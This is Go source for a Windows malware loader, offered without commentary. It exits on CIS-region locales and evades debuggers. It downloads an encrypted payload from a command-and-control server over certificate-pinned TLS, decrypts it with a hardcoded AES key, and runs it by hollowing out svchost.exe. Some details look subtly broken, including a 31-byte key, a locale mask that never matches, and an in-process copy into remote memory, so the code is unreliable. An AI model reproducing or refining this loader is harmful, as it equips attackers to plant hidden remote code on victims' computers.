package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"fmt"
	"net/http"
	"os"
	"runtime"
	"syscall"
	"time"
	"unsafe"
)

var (
	kernel32             = syscall.NewLazyDLL("kernel32.dll")
	ntdll                = syscall.NewLazyDLL("ntdll.dll")
	getUserDefaultLCID   = kernel32.NewProc("GetUserDefaultLCID")
	VirtualAllocEx       = kernel32.NewProc("VirtualAllocEx")
	VirtualProtectEx     = kernel32.NewProc("VirtualProtectEx")
	ReadProcessMemory    = kernel32.NewProc("ReadProcessMemory")
	CreateProcessW       = kernel32.NewProc("CreateProcessW")
	ResumeThread         = kernel32.NewProc("ResumeThread")
	GetThreadContext     = kernel32.NewProc("GetThreadContext")
	SetThreadContext     = kernel32.NewProc("SetThreadContext")
	NtUnmapViewOfSection = ntdll.NewProc("NtUnmapViewOfSection")
	RtlCopyMemory        = ntdll.NewProc("RtlCopyMemory")
	IsDebuggerPresent    = kernel32.NewProc("IsDebuggerPresent")
)

const (
	c2URL                   = ""
	expectedCertFingerprint = "a1b2c3d4e5f67890a1b2c3d4e5f67890a1b2c3d4e5f67890a1b2c3d4e5f67890"
)

type PROCESS_INFORMATION struct {
	hProcess    syscall.Handle
	hThread     syscall.Handle
	dwProcessId uint32
	dwThreadId  uint32
}

type STARTUPINFO struct {
	cb              uint32
	lpReserved      *uint16
	lpDesktop       *uint16
	lpTitle         *uint16
	dwX, dwY        uint32
	dwXSize         uint32
	dwYSize         uint32
	dwXCountChars   uint32
	dwYCountChars   uint32
	dwFillAttribute uint32
	dwFlags         uint32
	wShowWindow     uint16
	cbReserved2     uint16
	lpReserved2     *byte
	hStdInput       syscall.Handle
	hStdOutput      syscall.Handle
	hStdError       syscall.Handle
}

type CONTEXT struct {
	P1Home, P2Home, P3Home, P4Home, P5Home, P6Home uint64
	ContextFlags                                   uint32
	MxCsr                                          uint32
	SegCs, SegDs, SegEs, SegFs, SegGs, SegSs       uint32
	EFlags                                         uint32
	Dr0, Dr1, Dr2, Dr3, Dr6, Dr7                   uint64
	Rax, Rcx, Rdx, Rbx, Rsp, Rbp, Rsi, Rdi         uint64
	R8, R9, R10, R11, R12, R13, R14, R15           uint64
	Rip                                            uint64
	FltSave                                        [512]byte
}

const CONTEXT_FULL = 0x00100007

func antiDebug() {
	if runtime.GOOS == "windows" {
		dbg, _, _ := IsDebuggerPresent.Call()
		if dbg != 0 {
			for {
				time.Sleep(10 * time.Second)
			}
		}
	}
}

func getSystemLocale() uint32 {
	lcid, _, _ := getUserDefaultLCID.Call()
	return uint32(lcid)
}

func isRestrictedRegion() bool {
	lcid := getSystemLocale()

	restrictedLocales := map[uint32]string{
		0x419:  "Russian (Russia)",
		0x819:  "Russian (Russia, Alternative Sort)",
		0x423:  "Belarusian (Belarus)",
		0x1423: "Belarusian (Belarus, Legacy)",
		0x43F:  "Kazakh (Kazakhstan)",
		0x443F: "Kazakh (Kazakhstan, Cyrillic)",
		0x443:  "Uzbek (Uzbekistan, Latin)",
		0x843:  "Uzbek (Uzbekistan, Cyrillic)",
		0x42C:  "Azerbaijani (Azerbaijan, Cyrillic)",
		0x82C:  "Azerbaijani (Azerbaijan, Latin)",
		0x440:  "Kyrgyz (Kyrgyzstan)",
		0x428:  "Tajik (Tajikistan)",
		0x442:  "Turkmen (Turkmenistan)",
	}

	primaryLang := lcid & 0x3FF
	if _, exists := restrictedLocales[primaryLang]; exists {
		return true
	}

	return false
}

func equal(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

func fetchPayload() []byte {
	expectedFP, _ := hex.DecodeString(expectedCertFingerprint)

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
			VerifyPeerCertificate: func(rawCerts [][]byte, verifiedChains [][]*x509.Certificate) error {
				if len(rawCerts) == 0 {
					return &tls.CertificateVerificationError{}
				}
				cert, err := x509.ParseCertificate(rawCerts[0])
				if err != nil {
					return &tls.CertificateVerificationError{}
				}
				sum := sha256.Sum256(cert.Raw)
				if !equal(sum[:], expectedFP) {
					return &tls.CertificateVerificationError{}
				}
				return nil
			},
		},
	}
	client := &http.Client{
		Transport: tr,
		Timeout:   8 * time.Second,
	}
	resp, err := client.Get(c2URL)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	payload := make([]byte, 0, resp.ContentLength)
	buf := make([]byte, 4096)
	for {
		n, err := resp.Body.Read(buf)
		if n > 0 {
			payload = append(payload, buf[:n]...)
		}
		if err != nil {
			break
		}
	}
	return payload
}

func decrypt(payload []byte) []byte {
	if len(payload) < 16 {
		return nil
	}
	iv := payload[:16]
	ciphertext := payload[16:]
	key := []byte("32_byte_master_key_for_aes256!!")
	block, _ := aes.NewCipher(key)
	mode := cipher.NewCBCDecrypter(block, iv)
	decrypted := make([]byte, len(ciphertext))
	mode.CryptBlocks(decrypted, ciphertext)
	return decrypted
}

func hollowAndInject(shellcode []byte) {
	var si STARTUPINFO
	var pi PROCESS_INFORMATION
	svchostPath, _ := syscall.UTF16PtrFromString("C:\\Windows\\System32\\svchost.exe")
	cmdLine, _ := syscall.UTF16PtrFromString("svchost.exe -k netsvcs")

	si.cb = uint32(unsafe.Sizeof(si))
	ret, _, _ := CreateProcessW.Call(
		uintptr(unsafe.Pointer(svchostPath)),
		uintptr(unsafe.Pointer(cmdLine)),
		0, 0, 0,
		uintptr(0x04|0x08000000),
		0, 0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if ret == 0 {
		return
	}

	var ctx CONTEXT
	ctx.ContextFlags = CONTEXT_FULL
	GetThreadContext.Call(uintptr(pi.hThread), uintptr(unsafe.Pointer(&ctx)))

	peb := ctx.Rdx

	var imageBase uintptr
	ReadProcessMemory.Call(
		uintptr(pi.hProcess),
		uintptr(peb+0x10),
		uintptr(unsafe.Pointer(&imageBase)),
		8,
		0,
	)

	NtUnmapViewOfSection.Call(uintptr(pi.hProcess), imageBase)

	newBase, _, _ := VirtualAllocEx.Call(
		uintptr(pi.hProcess),
		imageBase,
		uintptr(len(shellcode)),
		0x3000,
		0x40,
	)
	if newBase == 0 {
		return
	}

	RtlCopyMemory.Call(
		newBase,
		uintptr(unsafe.Pointer(&shellcode[0])),
		uintptr(len(shellcode)),
	)

	ctx.Rip = uint64(newBase)
	SetThreadContext.Call(uintptr(pi.hThread), uintptr(unsafe.Pointer(&ctx)))

	ResumeThread.Call(uintptr(pi.hThread))
}

func main() {
	if isRestrictedRegion() {
		fmt.Println("[-] Приложение не может быть запущено в ограниченном регионе.")
		os.Exit(1)
	}
	antiDebug()
	raw := fetchPayload()
	if raw == nil {
		return
	}
	shellcode := decrypt(raw)
	if shellcode == nil {
		return
	}
	hollowAndInject(shellcode)
}
